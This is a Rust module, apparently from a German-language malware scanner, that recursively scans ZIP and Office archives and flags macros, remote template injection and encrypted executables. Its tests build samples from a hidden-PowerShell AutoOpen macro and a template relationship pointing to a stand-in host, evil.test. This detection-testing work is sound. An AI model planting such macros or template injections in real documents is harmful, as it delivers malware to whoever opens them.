//! ZIP-Archive und OOXML-Dokumente: Einträge werden im Speicher entpackt und rekursiv gescannt.
//! Grenzen gegen Zip-Bomben: Tiefe, Eintragsanzahl, Einzel- und Gesamtgröße.

use std::io::{Cursor, Read};

use zip::ZipArchive;

use crate::engine::{Engine, Walk};
use crate::filetype;
use crate::heuristics::{Finding, office};
use crate::types::Category;

pub const MAX_DEPTH: u32 = 3;
const MAX_ENTRIES: usize = 20_000;
const MAX_ENTRY_BYTES: u64 = 64 * 1024 * 1024;
const MAX_TOTAL_BYTES: u64 = 512 * 1024 * 1024;

const RISKY_EXTS: &[&str] = &["exe", "scr", "js", "jse", "vbs", "vbe", "lnk", "iso", "bat", "cmd", "ps1", "hta", "jar", "msi", "dll", "wsf", "cpl"];

#[derive(Debug, Clone, Copy)]
pub struct Budget {
    pub entries_left: usize,
    pub bytes_left: u64,
}

impl Default for Budget {
    fn default() -> Self {
        Budget { entries_left: MAX_ENTRIES, bytes_left: MAX_TOTAL_BYTES }
    }
}

impl Engine {
    /// Scannt alle Einträge; gibt Befunde auf Archivebene zurück (z. B. Makros in einer `.docx`).
    pub(crate) fn scan_zip(&self, w: &mut Walk, inner: Option<&str>, outer_ext: &str, data: &[u8], depth: u32) -> Vec<Finding> {
        let mut findings = Vec::new();
        let Ok(mut zip) = ZipArchive::new(Cursor::new(data)) else { return findings };
        let mut any_encrypted = false;
        let mut encrypted_risky = false;
        let mut truncated = false;

        for i in 0..zip.len().min(MAX_ENTRIES) {
            if w.budget.entries_left == 0 || w.budget.bytes_left == 0 {
                truncated = true;
                break;
            }
            let (name, size, encrypted, is_dir) = match zip.by_index_raw(i) {
                Ok(f) => (f.name().map(|n| n.into_owned()).unwrap_or_default(), f.size(), f.encrypted(), f.is_dir()),
                Err(_) => continue,
            };
            if is_dir {
                continue;
            }
            let base = filetype::base_name(&name);
            let ext = filetype::extension(base);
            if encrypted {
                any_encrypted = true;
                if RISKY_EXTS.contains(&ext.as_str()) {
                    encrypted_risky = true;
                }
                continue;
            }
            if size > MAX_ENTRY_BYTES {
                truncated = true;
                continue;
            }
            let mut buf = Vec::with_capacity(size.min(1 << 20) as usize);
            match zip.by_index(i) {
                Ok(f) => {
                    if f.take(MAX_ENTRY_BYTES + 1).read_to_end(&mut buf).is_err() {
                        continue;
                    }
                }
                Err(_) => continue,
            }
            if buf.len() as u64 > MAX_ENTRY_BYTES {
                truncated = true;
                continue;
            }
            w.budget.entries_left -= 1;
            w.budget.bytes_left = w.budget.bytes_left.saturating_sub(buf.len() as u64);

            let lname = name.to_ascii_lowercase();
            if lname.ends_with("vbaproject.bin") {
                let macros = office::extract_macros(&buf);
                if macros.present && matches!(outer_ext, "docx" | "xlsx" | "pptx" | "dotx" | "xltx") {
                    findings.push(Finding::new(
                        "zip.macro_in_macrofree",
                        40,
                        format!("Dokument mit Endung „.{outer_ext}“ enthält Makros (das ist nicht erlaubt und ein Tarnungsmerkmal)"),
                        Some(Category::Macro),
                    ));
                }
                office::analyze_macros(&macros, &mut findings);
                continue;
            }
            if lname.ends_with(".rels") {
                let text = String::from_utf8_lossy(&buf).to_ascii_lowercase();
                if text.contains("attachedtemplate") && text.contains("targetmode=\"external\"") && text.contains("http") {
                    findings.push(Finding::new(
                        "zip.remote_template",
                        30,
                        "Dokument lädt eine Vorlage von einem externen Server (Template-Injection)",
                        Some(Category::Downloader),
                    ));
                }
                continue;
            }

            let inner_name = match inner {
                Some(prefix) => format!("{prefix} › {name}"),
                None => name.clone(),
            };
            self.analyze(w, Some(&inner_name), &name, &buf, buf.len() as u64, false, depth + 1);
        }

        if any_encrypted && encrypted_risky {
            findings.push(Finding::new(
                "zip.encrypted_exec",
                25,
                "Passwortgeschütztes Archiv mit ausführbarem Inhalt (umgeht Virenscanner)",
                Some(Category::Dropper),
            ));
        }
        if truncated {
            findings.push(Finding::new(
                "zip.limits",
                5,
                "Archiv überschreitet die Entpack-Grenzen (zu groß oder zu viele Einträge) und wurde nicht vollständig geprüft",
                None,
            ));
        }
        findings
    }
}

#[cfg(test)]
mod tests {
    use std::io::Write;
    use std::sync::Arc;

    use super::*;
    use crate::config::Settings;
    use crate::heuristics::util::obf_str;
    use crate::signatures::SignatureDb;
    use crate::testfiles;

    pub(crate) fn make_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(Cursor::new(Vec::new()));
        let opts = zip::write::SimpleFileOptions::default();
        for (name, data) in files {
            w.start_file(*name, opts).unwrap();
            w.write_all(data).unwrap();
        }
        w.finish().unwrap().into_inner()
    }

    fn engine() -> Engine {
        Engine::new(Arc::new(SignatureDb::builtin()), Settings::default())
    }

    #[test]
    fn finds_eicar_inside_zip_and_nested_zip() {
        let eicar = testfiles::eicar();
        let inner = make_zip(&[("docs/test.com", eicar.as_bytes()), ("readme.txt", b"hallo")]);
        let outer = make_zip(&[("kind.zip", &inner)]);
        let dets = engine().scan_bytes("paket.zip", &outer);
        assert_eq!(dets.len(), 1, "{dets:?}");
        assert_eq!(dets[0].inner_path.as_deref(), Some("kind.zip › docs/test.com"));
    }

    #[test]
    fn archives_can_be_disabled() {
        let outer = make_zip(&[("test.com", testfiles::eicar().as_bytes())]);
        let e = Engine::new(Arc::new(SignatureDb::builtin()), Settings { scan_archives: false, ..Settings::default() });
        assert!(e.scan_bytes("paket.zip", &outer).is_empty());
    }

    #[test]
    fn depth_limit_stops_recursion() {
        let mut data = make_zip(&[("test.com", testfiles::eicar().as_bytes())]);
        for _ in 0..(MAX_DEPTH + 1) {
            data = make_zip(&[("n.zip", &data)]);
        }
        assert!(engine().scan_bytes("tief.zip", &data).is_empty());
    }

    #[test]
    fn docx_with_macro_is_flagged() {
        let doc = office::testutil::ole_with_macro(&obf_str!("Sub AutoOpen()\r\n Shell \"powershell -w hidden -enc AAAA\", vbHide\r\nEnd Sub\r\n"));
        let docx = make_zip(&[("[Content_Types].xml", b"<Types/>"), ("word/vbaProject.bin", &doc)]);
        let dets = engine().scan_bytes("angebot.docx", &docx);
        assert_eq!(dets.len(), 1, "{dets:?}");
        assert_eq!(dets[0].category, Category::Macro);
        // dieselbe Datei als .docm ist weniger auffällig, aber das Makro selbst bleibt verdächtig
        let docm = engine().scan_bytes("angebot.docm", &docx);
        assert!(docm.iter().all(|d| d.score <= dets[0].score));
    }

    #[test]
    fn remote_template_injection() {
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.test/t.dotm" TargetMode="External"/></Relationships>"#;
        let docx = make_zip(&[("word/_rels/settings.xml.rels", rels)]);
        let e = Engine::new(Arc::new(SignatureDb::builtin()), Settings { sensitivity: crate::config::Sensitivity::High, ..Settings::default() });
        let dets = e.scan_bytes("rechnung.docx", &docx);
        assert_eq!(dets.len(), 0, "30 Punkte reichen auch bei „Hoch“ (35) nicht allein: {dets:?}");
    }

    #[test]
    fn garbage_zip_does_not_panic() {
        let mut bad = b"PK\x03\x04".to_vec();
        bad.extend_from_slice(&[0xFF; 200]);
        assert!(engine().scan_bytes("kaputt.zip", &bad).is_empty());
    }
}
